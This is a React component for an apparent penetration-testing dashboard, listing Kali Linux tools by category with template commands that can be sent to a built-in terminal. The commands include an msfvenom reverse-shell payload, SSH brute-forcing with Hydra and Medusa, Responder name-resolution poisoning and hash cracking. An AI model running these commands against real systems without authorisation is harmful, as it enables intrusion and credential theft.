import React, { useState, useEffect } from 'react';
import { Search, Star, Terminal as TermIcon, Wrench, Shield, Globe, Eye, Key, Activity, Zap, ChevronDown, ChevronRight } from 'lucide-react';

const CATEGORIES = [
  {
    id: 'recon', name: 'Reconnaissance',
    icon: <Search className="w-3.5 h-3.5" />, color: 'text-nexus-blue', border: 'border-nexus-blue/20', bg: 'bg-nexus-blue/5', dot: 'bg-nexus-blue',
    tools: [
      { name: 'Nmap', desc: 'Port scanning, service detection & OS fingerprinting', tags: ['scan', 'network'], cmd: 'nmap -sV -sC -O <target>' },
      { name: 'Masscan', desc: 'High-speed asynchronous TCP port scanner', tags: ['scan', 'fast'], cmd: 'masscan <target> -p1-65535 --rate=1000' },
      { name: 'RustScan', desc: 'Modern port scanner with scripting support', tags: ['scan', 'fast'], cmd: 'rustscan -a <target> -- -sV' },
      { name: 'AutoRecon', desc: 'Multi-tool automated reconnaissance', tags: ['scan', 'automated'], cmd: 'autorecon <target>' },
      { name: 'NetDiscover', desc: 'ARP-based live host discovery', tags: ['discovery', 'layer2'], cmd: 'netdiscover -r <target>/24' },
      { name: 'arp-scan', desc: 'Layer 2 host discovery via ARP requests', tags: ['discovery', 'layer2'], cmd: 'arp-scan --local' },
      { name: 'Fierce', desc: 'DNS subdomain brute-force scanner', tags: ['dns', 'enum'], cmd: 'fierce --domain <domain>' },
      { name: 'dnsenum', desc: 'DNS enumeration with zone transfer', tags: ['dns', 'enum'], cmd: 'dnsenum <domain>' },
      { name: 'dnsrecon', desc: 'Advanced DNS reconnaissance tool', tags: ['dns', 'enum'], cmd: 'dnsrecon -d <domain>' },
    ]
  },
  {
    id: 'web', name: 'Web Application',
    icon: <Globe className="w-3.5 h-3.5" />, color: 'text-cyber-lime', border: 'border-cyber-lime/20', bg: 'bg-cyber-lime/5', dot: 'bg-cyber-lime',
    tools: [
      { name: 'Nikto', desc: 'Web server vulnerability scanner', tags: ['web', 'vuln'], cmd: 'nikto -h <target>' },
      { name: 'Gobuster', desc: 'Directory/file & DNS subdomain brute-force', tags: ['web', 'fuzz'], cmd: 'gobuster dir -u <target> -w /usr/share/wordlists/common.txt' },
      { name: 'FFUF', desc: 'Fast web fuzzer for directories & parameters', tags: ['web', 'fuzz'], cmd: 'ffuf -u <target>/FUZZ -w /usr/share/wordlists/common.txt' },
      { name: 'Dirb', desc: 'Web content scanner for hidden paths', tags: ['web', 'fuzz'], cmd: 'dirb <target>' },
      { name: 'WFuzz', desc: 'Web application fuzzer for all inputs', tags: ['web', 'fuzz'], cmd: 'wfuzz -c -z file,/usr/share/wordlists/common.txt <target>/FUZZ' },
      { name: 'Nuclei', desc: 'Template-based vulnerability scanner', tags: ['web', 'vuln'], cmd: 'nuclei -u <target>' },
      { name: 'WPScan', desc: 'WordPress vulnerability scanner', tags: ['web', 'cms'], cmd: 'wpscan --url <target>' },
      { name: 'WhatWeb', desc: 'Website technology fingerprinting', tags: ['web', 'fingerprint'], cmd: 'whatweb <target>' },
      { name: 'SQLMap', desc: 'SQL injection detection & exploitation', tags: ['web', 'inject'], cmd: 'sqlmap -u <target> --batch' },
      { name: 'Dalfox', desc: 'XSS scanning & parameter analysis', tags: ['web', 'xss'], cmd: 'dalfox url <target>' },
      { name: 'FeroxBuster', desc: 'Recursive content discovery tool', tags: ['web', 'fuzz'], cmd: 'feroxbuster -u <target>' },
      { name: 'wafw00f', desc: 'Web application firewall detection', tags: ['web', 'waf'], cmd: 'wafw00f <target>' },
    ]
  },
  {
    id: 'exploit', name: 'Exploitation',
    icon: <Zap className="w-3.5 h-3.5" />, color: 'text-alert-red', border: 'border-alert-red/20', bg: 'bg-alert-red/5', dot: 'bg-alert-red',
    tools: [
      { name: 'SearchSploit', desc: 'Local Exploit-DB search engine', tags: ['search', 'cve'], cmd: 'searchsploit <query>' },
      { name: 'MSFVenom', desc: 'Metasploit payload generator', tags: ['payload', 'shell'], cmd: 'msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f elf -o shell.elf' },
      { name: 'Metasploit', desc: 'Full exploitation framework', tags: ['framework', 'exploit'], cmd: 'msfconsole -q' },
      { name: 'Hydra', desc: 'Online password brute-forcing', tags: ['auth', 'brute'], cmd: 'hydra -l admin -P /usr/share/wordlists/rockyou.txt <target> ssh' },
      { name: 'Medusa', desc: 'Parallel network login brute-forcer', tags: ['auth', 'brute'], cmd: 'medusa -h <target> -u admin -P /usr/share/wordlists/rockyou.txt -M ssh' },
    ]
  },
  {
    id: 'postexploit', name: 'Post-Exploitation',
    icon: <Shield className="w-3.5 h-3.5" />, color: 'text-orange-400', border: 'border-orange-400/20', bg: 'bg-orange-400/5', dot: 'bg-orange-400',
    tools: [
      { name: 'enum4linux', desc: 'SMB/CIFS enumeration for Windows targets', tags: ['smb', 'windows'], cmd: 'enum4linux -a <target>' },
      { name: 'smbmap', desc: 'SMB share enumeration & management', tags: ['smb', 'share'], cmd: 'smbmap -H <target>' },
      { name: 'netexec', desc: 'Network service exploitation toolkit', tags: ['smb', 'windows'], cmd: 'netexec smb <target>' },
      { name: 'rpcclient', desc: 'MS-RPC client for Windows domain ops', tags: ['rpc', 'windows'], cmd: 'rpcclient -U "" <target>' },
      { name: 'Responder', desc: 'LLMNR/NBT-NS/mDNS poisoning', tags: ['poison', 'spoof'], cmd: 'responder -I eth0' },
    ]
  },
  {
    id: 'forensics', name: 'Forensics & RE',
    icon: <Eye className="w-3.5 h-3.5" />, color: 'text-purple-400', border: 'border-purple-400/20', bg: 'bg-purple-400/5', dot: 'bg-purple-400',
    tools: [
      { name: 'strings', desc: 'Extract printable strings from binaries', tags: ['binary', 're'], cmd: 'strings <file>' },
      { name: 'binwalk', desc: 'Firmware analysis & file extraction', tags: ['firmware', 'extract'], cmd: 'binwalk <file>' },
      { name: 'exiftool', desc: 'File metadata extraction & analysis', tags: ['metadata', 'forensics'], cmd: 'exiftool <file>' },
      { name: 'Volatility', desc: 'Memory forensics analysis framework', tags: ['memory', 'dump'], cmd: 'volatility -f <dumpfile> imageinfo' },
      { name: 'foremost', desc: 'File carving from raw disk images', tags: ['carve', 'recover'], cmd: 'foremost -i <file>' },
      { name: 'objdump', desc: 'Binary object code analysis & disassembly', tags: ['binary', 'disasm'], cmd: 'objdump -d <file>' },
      { name: 'GDB', desc: 'GNU debugger for dynamic binary analysis', tags: ['debug', 'binary'], cmd: 'gdb <file>' },
      { name: 'radare2', desc: 'Reverse engineering framework', tags: ['framework', 'disasm'], cmd: 'r2 <file>' },
      { name: 'ROPgadget', desc: 'Find ROP gadgets in ELF/PE binaries', tags: ['rop', 'exploit'], cmd: 'ROPgadget --binary <file>' },
    ]
  },
  {
    id: 'osint', name: 'OSINT',
    icon: <Activity className="w-3.5 h-3.5" />, color: 'text-cyan-400', border: 'border-cyan-400/20', bg: 'bg-cyan-400/5', dot: 'bg-cyan-400',
    tools: [
      { name: 'theHarvester', desc: 'Email, subdomain & name OSINT gathering', tags: ['email', 'domain'], cmd: 'theHarvester -d <domain> -b google' },
      { name: 'recon-ng', desc: 'Web reconnaissance framework', tags: ['framework', 'osint'], cmd: 'recon-ng' },
      { name: 'subfinder', desc: 'Passive subdomain discovery tool', tags: ['subdomain', 'passive'], cmd: 'subfinder -d <domain>' },
      { name: 'Amass', desc: 'Network mapping & attack surface enumeration', tags: ['subdomain', 'enum'], cmd: 'amass enum -d <domain>' },
      { name: 'httpx', desc: 'HTTP probing & response analysis', tags: ['web', 'probe'], cmd: 'httpx -l targets.txt' },
      { name: 'katana', desc: 'Web crawling & endpoint discovery', tags: ['crawl', 'endpoint'], cmd: 'katana -u <target>' },
    ]
  },
  {
    id: 'password', name: 'Password Attacks',
    icon: <Key className="w-3.5 h-3.5" />, color: 'text-yellow-400', border: 'border-yellow-400/20', bg: 'bg-yellow-400/5', dot: 'bg-yellow-400',
    tools: [
      { name: 'John', desc: 'John the Ripper password cracker', tags: ['crack', 'hash'], cmd: 'john --wordlist=/usr/share/wordlists/rockyou.txt <hashfile>' },
      { name: 'Hashcat', desc: 'GPU-accelerated password cracking', tags: ['crack', 'gpu'], cmd: 'hashcat -m 0 -a 0 <hashfile> /usr/share/wordlists/rockyou.txt' },
      { name: 'Crunch', desc: 'Custom wordlist generator', tags: ['wordlist', 'generate'], cmd: 'crunch 8 10 abcdef123 -o wordlist.txt' },
    ]
  },
  {
    id: 'utility', name: 'Network Utility',
    icon: <Wrench className="w-3.5 h-3.5" />, color: 'text-slate-400', border: 'border-slate-400/20', bg: 'bg-slate-400/5', dot: 'bg-slate-400',
    tools: [
      { name: 'curl', desc: 'HTTP/S data transfer & API testing tool', tags: ['http', 'client'], cmd: 'curl -v <target>' },
      { name: 'socat', desc: 'Multipurpose relay for bidirectional data', tags: ['relay', 'proxy'], cmd: 'socat TCP-LISTEN:4444,fork TCP:<target>:80' },
      { name: 'ncat', desc: 'Network connection & debugging utility', tags: ['net', 'debug'], cmd: 'ncat -v <target> <port>' },
      { name: 'proxychains', desc: 'Force TCP traffic through proxy chains', tags: ['proxy', 'anon'], cmd: 'proxychains nmap -sT <target>' },
      { name: 'tcpdump', desc: 'Command-line packet capture & analysis', tags: ['packet', 'capture'], cmd: 'tcpdump -i eth0 host <target>' },
    ]
  }
];

export default function ToolLibrary({ call, backendOnline, onAsk }) {
  const [search, setSearch] = useState('');
  const [favorites, setFavorites] = useState(() => {
    try { return JSON.parse(localStorage.getItem('cyberai_fav_tools') || '[]'); } catch { return []; }
  });
  const [collapsed, setCollapsed] = useState({});

  useEffect(() => {
    localStorage.setItem('cyberai_fav_tools', JSON.stringify(favorites));
  }, [favorites]);

  const allTools = CATEGORIES.flatMap(c => c.tools);
  const searchResults = search.trim()
    ? allTools.filter(t =>
        t.name.toLowerCase().includes(search.toLowerCase()) ||
        t.desc.toLowerCase().includes(search.toLowerCase()) ||
        t.tags.some(tag => tag.includes(search.toLowerCase()))
      )
    : null;

  const toggleFav = (name) => {
    setFavorites(prev =>
      prev.includes(name) ? prev.filter(n => n !== name) : [...prev, name]
    );
  };

  const runInTerminal = (cmd) => {
    window.dispatchEvent(new CustomEvent('cyberai:nav', { detail: { tab: 'terminal' } }));
    setTimeout(() => {
      window.dispatchEvent(new CustomEvent('cyberai:exec', { detail: cmd }));
    }, 100);
  };

  const displayCategories = searchResults !== null
    ? [{ id: 'results', name: 'Search Results', icon: <Search className="w-3.5 h-3.5" />, color: 'text-white', border: 'border-white/20', bg: 'bg-white/5', dot: 'bg-white', tools: searchResults }]
    : CATEGORIES;

  return (
    <div className="space-y-6 animate-in fade-in duration-500">
      <div className="flex justify-between items-center mb-6">
        <div>
          <h2 className="text-3xl font-bold text-white mb-1 uppercase tracking-tight italic">Tool Library</h2>
          <p className="text-sm text-text-dim flex items-center gap-2">
            <Wrench className="w-3 h-3 text-nexus-blue" />
            Kali Linux Arsenal &mdash; {allTools.length} registered tools
          </p>
        </div>
      </div>

      <div className="bg-panel/30 backdrop-blur-md border border-slate-800/50 p-4 rounded-2xl shadow-xl">
        <div className="relative group">
          <Search className="absolute left-4 top-3.5 w-5 h-5 text-slate-500 group-focus-within:text-nexus-blue transition-colors" />
          <input
            type="text"
            placeholder="Search tools by name, description, or tag..."
            className="w-full bg-ink/60 border border-slate-800 text-white p-4 pl-12 rounded-xl focus:border-nexus-blue focus:ring-1 focus:ring-nexus-blue/20 outline-none transition-all placeholder:text-slate-600 font-medium text-sm"
            value={search}
            onChange={e => setSearch(e.target.value)}
          />
        </div>
      </div>

      {favorites.length > 0 && !search.trim() && (
        <div className="bg-panel/20 backdrop-blur-md border border-yellow-500/20 p-4 rounded-2xl">
          <div className="flex items-center gap-2 text-[10px] font-black text-yellow-400 uppercase tracking-widest mb-3">
            <Star className="w-3 h-3 fill-yellow-400" /> Favorites
          </div>
          <div className="flex flex-wrap gap-2">
            {favorites.map(name => {
              const tool = allTools.find(t => t.name === name);
              if (!tool) return null;
              return (
                <button
                  key={name}
                  onClick={() => runInTerminal(tool.cmd)}
                  className="px-3 py-1.5 bg-yellow-400/10 hover:bg-yellow-400/20 border border-yellow-400/30 rounded-full text-[10px] text-yellow-300 font-medium transition-all flex items-center gap-2"
                >
                  <Zap className="w-3 h-3" /> {name}
                </button>
              );
            })}
          </div>
        </div>
      )}

      {displayCategories.map(cat => {
        const isCol = collapsed[cat.id];
        return (
          <div key={cat.id} className={`${cat.bg} backdrop-blur-sm border ${cat.border} rounded-2xl overflow-hidden transition-all`}>
            <button
              onClick={() => setCollapsed(prev => ({ ...prev, [cat.id]: !prev[cat.id] }))}
              className="w-full flex items-center justify-between p-4 bg-deep/40 hover:bg-deep/60 transition-colors"
            >
              <div className="flex items-center gap-3">
                <div className={`p-2 rounded-lg ${cat.bg} border ${cat.border}`}>
                  {cat.icon}
                </div>
                <div>
                  <h3 className={`text-xs font-black uppercase tracking-widest ${cat.color}`}>{cat.name}</h3>
                  <span className="text-[9px] text-slate-500 font-mono">{cat.tools.length} tools</span>
                </div>
              </div>
              {isCol ? <ChevronRight className="w-4 h-4 text-slate-500" /> : <ChevronDown className="w-4 h-4 text-slate-500" />}
            </button>

            {!isCol && (
              <div className="p-4 grid grid-cols-1 sm:grid-cols-2 xl:grid-cols-3 gap-3">
                {cat.tools.map(tool => {
                  const isFav = favorites.includes(tool.name);
                  return (
                    <div
                      key={tool.name}
                      className="bg-deep/60 border border-slate-800/50 hover:border-slate-700/80 rounded-xl p-4 transition-all group hover:bg-deep/80"
                    >
                      <div className="flex items-start justify-between mb-2">
                        <div className="flex items-center gap-2">
                          <div className={`w-1.5 h-1.5 rounded-full ${cat.dot} animate-pulse`} />
                          <h4 className="text-xs font-bold text-white group-hover:text-nexus-blue transition-colors">{tool.name}</h4>
                        </div>
                        <button
                          onClick={() => toggleFav(tool.name)}
                          className={`p-1 rounded transition-all shrink-0 ${isFav ? 'text-yellow-400' : 'text-slate-700 hover:text-slate-500'}`}
                        >
                          <Star className={`w-3.5 h-3.5 ${isFav ? 'fill-yellow-400' : ''}`} />
                        </button>
                      </div>
                      <p className="text-[10px] text-text-dim leading-relaxed mb-3 min-h-[2.5em]">{tool.desc}</p>
                      <div className="flex items-center justify-between">
                        <div className="flex gap-1.5 flex-wrap">
                          {tool.tags.map(tag => (
                            <span key={tag} className={`text-[7px] font-bold uppercase tracking-widest px-1.5 py-0.5 rounded border ${cat.border} ${cat.color}`}>
                              {tag}
                            </span>
                          ))}
                        </div>
                        <button
                          onClick={() => runInTerminal(tool.cmd)}
                          className="p-1.5 rounded-lg bg-nexus-blue/10 hover:bg-nexus-blue/20 border border-nexus-blue/20 text-nexus-blue transition-all opacity-0 group-hover:opacity-100"
                          title="Run in Kali Console"
                        >
                          <TermIcon className="w-3.5 h-3.5" />
                        </button>
                      </div>
                    </div>
                  );
                })}
              </div>
            )}
          </div>
        );
      })}
    </div>
  );
}
